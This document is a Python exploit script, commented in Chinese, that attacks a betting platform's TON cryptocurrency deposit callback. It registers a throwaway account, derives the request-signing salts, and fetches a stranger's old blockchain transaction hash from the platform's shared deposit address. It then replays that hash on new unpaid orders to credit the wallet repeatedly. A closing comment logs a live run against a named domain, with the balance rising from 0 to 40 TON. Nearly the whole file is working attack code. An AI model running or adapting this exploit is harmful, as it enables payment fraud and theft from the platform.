#!/usr/bin/env python3
"""
EaglePOP / vpbet1 系白标：TON 充值回调交易哈希重放 -> 资金注入（可无限叠加）

漏洞点: POST /api/web/pay/rechargeCallBack
  服务端只拿客户端给的 hash 去链上查，查到有效转账就入账，不校验
  ① 付款方是不是本人 ② 交易时间/金额/收款地址是否与本订单绑定 ③ 该 hash 是否已用过。
  结果: 用一笔他人 31 天前转入平台共享收款地址的历史交易 hash，
        可在任意多笔新建 TON 订单上重复提交，每提交一次 wallet += amount。

用法:
  python3 ton_replay.py https://<TARGET> 10
退出码 0 表示至少完成一次 wallet 递增。

注意: 本脚本只对"自己有权限测试的目标"使用；只读公共链，不广播任何链上交易。
"""
import hashlib
import json
import secrets
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

T_HOST = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://vpbet1.us"
AMOUNT = sys.argv[2] if len(sys.argv) > 2 else "10"
UA = "Mozilla/5.0"
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
TOKEN = None
_SALTS = None


def md5(s):
    return hashlib.md5(s.encode()).hexdigest()


def http(url, data=None, headers=None, method="POST", timeout=60):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")


# ---------- share 签名层（无密钥 MD5，盐匿名可得） ----------
def salts():
    global _SALTS
    if _SALTS:
        return _SALTS
    body = json.dumps({"domain": T_HOST, "shareCode": ""}).encode()
    _, txt = http(T_HOST + "/api/web/hall/platform", body,
                  {"Content-Type": "application/json", "User-Agent": UA})
    d = json.loads(txt)["data"]
    _SALTS = (d["shareChatMessage"], d["shareChatRoomMessage"])
    print("[*] salts =", _SALTS)
    return _SALTS


def make_share(path, body):
    chat, room = salts()
    sp = path.split("?")[0]
    if body is None or (isinstance(body, dict) and not body):
        s = sp
    else:
        s = json.dumps(body, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
    return md5(md5(chat) + s + md5(room))


def api(path, body=None, method="POST", token=None, quiet=False):
    h = {"Content-Type": "application/json", "User-Agent": UA,
         "tid": "10", "channel": "1000", "areaCode": "US",
         "flinkServerRegion": "US", "language": "en"}
    tk = token if token is not None else TOKEN
    if tk:
        h["token"] = tk
    sp = path.split("?")[0]
    h["share"] = make_share(sp, None if method == "GET" else body)
    if method == "GET":
        if body:
            path += ("&" if "?" in path else "?") + urllib.parse.urlencode(body)
        st, txt = http(T_HOST + "/api" + path, None, h, "GET")
    else:
        data = json.dumps(body, ensure_ascii=False).encode() if body is not None else b"{}"
        st, txt = http(T_HOST + "/api" + path, data, h, "POST")
    if not quiet:
        print("    %s %s -> %s %s" % (method, sp, st, txt[:220].replace("\n", " ")))
    return st, txt


def jload(txt, default=None):
    try:
        return json.loads(txt)
    except Exception:
        return default


# ---------- 业务动作 ----------
def register():
    global TOKEN
    acct = secrets.token_hex(16)
    st, txt = api("/web/visitorRegister",
                  {"accountName": acct, "password": "a123123",
                   "areaCode": "US", "mobileArea": "1"}, token=False)
    TOKEN = ((jload(txt) or {}).get("data") or {}).get("token")
    print("[*] account =", acct, " token_len =", len(TOKEN or ""))
    return TOKEN


def ton_config():
    st, txt = api("/web/rechargeConfig/listNew", {"currency": "TON"})
    found = []

    def walk(o):
        if isinstance(o, dict):
            if o.get("id") and str(o.get("payType", "")).lower() == "ton":
                found.append(o)
            for v in o.values():
                walk(v)
        elif isinstance(o, list):
            for v in o:
                walk(v)

    walk(jload(txt) or {})
    if not found:
        raise SystemExit("[-] 未找到 TON 充值渠道，换个 currency 或看完整响应")
    cfg = found[0]
    print("[*] TON payConfigId =", cfg["id"], "type =", cfg.get("type"),
          "min/max =", cfg.get("rechargeMin"), cfg.get("rechargeMax"))
    return str(cfg["id"])


def new_order(pay_cfg, amount):
    st, txt = api("/web/pay/recharge",
                  {"currency": "TON", "payConfigId": pay_cfg,
                   "amount": str(amount), "rechargeType": 1})
    d = (jload(txt) or {}).get("data") or {}
    print("[*] order =", d.get("orderNumber"), " shared_addr =", d.get("payUrl"))
    return d.get("orderNumber"), d.get("payUrl")


def order_status(order):
    st, txt = api("/web/pay/getRechargeOrderStatus", {"orderNumber": order}, quiet=True)
    return (jload(txt) or {}).get("data")


def wallet(ccy="TON"):
    st, txt = api("/web/player/getWalletInfo", None, method="GET", quiet=True)
    for w in ((jload(txt) or {}).get("data") or []):
        if w.get("currency") == ccy:
            return w
    return None


def ton_txs(addr, limit=30):
    url = ("https://toncenter.com/api/v2/getTransactions?" +
           urllib.parse.urlencode({"address": addr, "limit": limit}))
    st, txt = http(url, None, {"User-Agent": UA}, "GET", timeout=60)
    return ((jload(txt) or {}).get("result")) or []


def find_replay_hash(shared_addr, amount_ton, min_age_sec=86400):
    """在平台共享收款地址上挑一笔真实的历史入账，回溯付款方外部消息 hash。"""
    want = int(float(amount_ton) * 1e9)
    now = int(time.time())
    for tx in ton_txs(shared_addr):
        im = tx.get("in_msg") or {}
        val = int(im.get("value") or 0)
        ut = int(tx.get("utime") or 0)
        src = im.get("source") or ""
        if val >= want and src and (now - ut) > min_age_sec:
            print("[*] 命中历史入账: %s TON  utime=%s  source=%s" % (val / 1e9, ut, src))
            # 付款方那笔外部转入的 in_msg hash 才是平台认的凭证
            for ptx in ton_txs(src, 50):
                if int(ptx.get("utime") or 0) == ut:
                    h = ((ptx.get("in_msg") or {}).get("hash"))
                    if h:
                        hh = h if len(h) == 64 else h.hex() if isinstance(h, bytes) else str(h)
                        print("[*] replay hash =", hh)
                        return hh
    return None


def main():
    print("[*] target =", T_HOST, " amount =", AMOUNT)
    register()
    cfg = ton_config()

    print("[*] --- 建单 1 并读链上凭证 ---")
    order, shared = new_order(cfg, AMOUNT)
    print("[*] status(before) =", order_status(order))
    replay = find_replay_hash(shared, AMOUNT)
    if not replay:
        raise SystemExit("[-] 未在该共享地址上找到可用历史入账交易，人工去 toncenter 挑一笔")

    print("[*] --- 回调 1（他人历史交易 hash + 自己未付款订单） ---")
    api("/web/pay/rechargeCallBack",
        {"hash": replay, "orderNumber": order, "amount": int(float(AMOUNT))})
    time.sleep(5)
    print("[*] wallet =", wallet(), " status =", order_status(order))

    print("[*] --- 叠加验证：新单 + 同一 hash，再对旧单重复提交 ---")
    for i in range(2):
        o2, _ = new_order(cfg, AMOUNT)
        api("/web/pay/rechargeCallBack",
            {"hash": replay, "orderNumber": o2, "amount": int(float(AMOUNT))})
        time.sleep(3)
        print("[*] wallet =", wallet(), " status =", order_status(o2))
    api("/web/pay/rechargeCallBack",
        {"hash": replay, "orderNumber": order, "amount": int(float(AMOUNT))})
    time.sleep(3)
    print("[*] wallet =", wallet(), " 旧单 status =", order_status(order))

    print("[*] --- 账本联动与可提现性 ---")
    api("/web/cashConfig/fee", {"currency": "TON"})
    api("/web/cashConfig/TON/listNew", {}, quiet=True)

    print("[*] --- 对照：假 hash 应被置 3（约 30s+），证明 2 是链上取数成功而非超时 ---")
    of, _ = new_order(cfg, AMOUNT)
    api("/web/pay/rechargeCallBack",
        {"hash": "ab" * 32, "orderNumber": of, "amount": int(float(AMOUNT))}, quiet=True)
    for i in range(6):
        time.sleep(10)
        s = order_status(of)
        print("    t+%ds fake-hash status = %s" % (10 * (i + 1), s))
        if isinstance(s, dict) and str(s.get("paymentStatus")) == "3":
            break


if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 本案实测（2026-11-11，task#84 / finding_id=783，https://vpbet1.us）
#   salts: shareChatMessage=jackpot  shareChatRoomMessage=bonus
#   渠道: id=436 payType=ton type=43 rechargeMin=10 rechargeMax=5000
#   共享收款地址: UQCZ6qKBR4n7bMa3290JMlJh8izfgIVX6mbNYLqxim4kBvli
#   重放 hash (d1f47...41a14) 来源: 该地址 31 天前 utime=1791764903 他人转入 10 TON 的付款方外部消息
#   结果: wallet TON 0.00 -> 10 -> 20 -> 30 -> 40
#         三单 getRechargeOrderStatus 均 paymentStatus=2
#         cashConfig/fee.exchangeNeedWater 10 -> 40（与 wallet 同步）
#         remainBalance 恒 0.00；cashConfig/TON/listNew 的 configCashList/networksList 为空
#   结论: 账本注入成立且可无限叠加；TON 无出款通道，未转化为可提现资金（不要写成已出金）
# ---------------------------------------------------------------------------
